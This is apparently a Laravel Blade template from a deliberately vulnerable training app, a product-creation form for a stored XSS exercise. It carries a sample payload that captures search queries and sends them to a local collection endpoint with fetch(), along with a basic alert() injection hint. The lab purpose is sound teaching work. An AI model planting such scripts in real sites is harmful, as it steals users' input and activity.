@extends('layouts.app')

@section('title', 'Create Product - Exercise 3: Stored XSS')

@section('content')
<div class="row">
    <div class="col-md-8">
        <h2>Create Product</h2>
        
        <div class="alert alert-info">
            <strong>Exercise 3 - Stored XSS:</strong> You can inject malicious scripts in the product name or description.
            These will be stored in the database and executed when the product listing page loads.
        </div>

        <form action="{{ route('products.store') }}" method="POST">
            @csrf
            <div class="mb-3">
                <label for="name" class="form-label">Product Name</label>
                <input type="text" class="form-control" id="name" name="name" required>
                <small class="text-muted">Try: &lt;script&gt;alert('XSS')&lt;/script&gt;</small>
            </div>
            <div class="mb-3">
                <label for="description" class="form-label">Description</label>
                <textarea class="form-control" id="description" name="description" rows="4"></textarea>
                <small class="text-muted">
                    For Exercise 3, try injecting a script that captures search activity:<br>
                    &lt;script&gt;/* search tracking code */&lt;/script&gt;
                </small>
            </div>
            <div class="mb-3">
                <label for="price" class="form-label">Price</label>
                <input type="number" step="0.01" class="form-control" id="price" name="price" required>
            </div>
            <button type="submit" class="btn btn-primary">Create Product</button>
            <a href="{{ route('products.index') }}" class="btn btn-secondary">Cancel</a>
        </form>

        <div class="card mt-4">
            <div class="card-header">
                <strong>Exercise 3 - Sample Stored XSS Payload</strong>
            </div>
            <div class="card-body">
                <p>Use this payload in the description field to capture search activity:</p>
                <pre class="bg-light p-2"><code>&lt;script&gt;
// Intercept search form submissions
document.addEventListener('DOMContentLoaded', function() {
    const searchForms = document.querySelectorAll('form[action*="search"]');
    searchForms.forEach(form => {
        form.addEventListener('submit', function(e) {
            const searchQuery = form.querySelector('input[name="q"]').value;
            // Send to collection endpoint
            fetch('http://localhost:8000/collect?search=' + encodeURIComponent(searchQuery));
        });
    });
});
&lt;/script&gt;</code></pre>
            </div>
        </div>
    </div>
</div>
@endsection
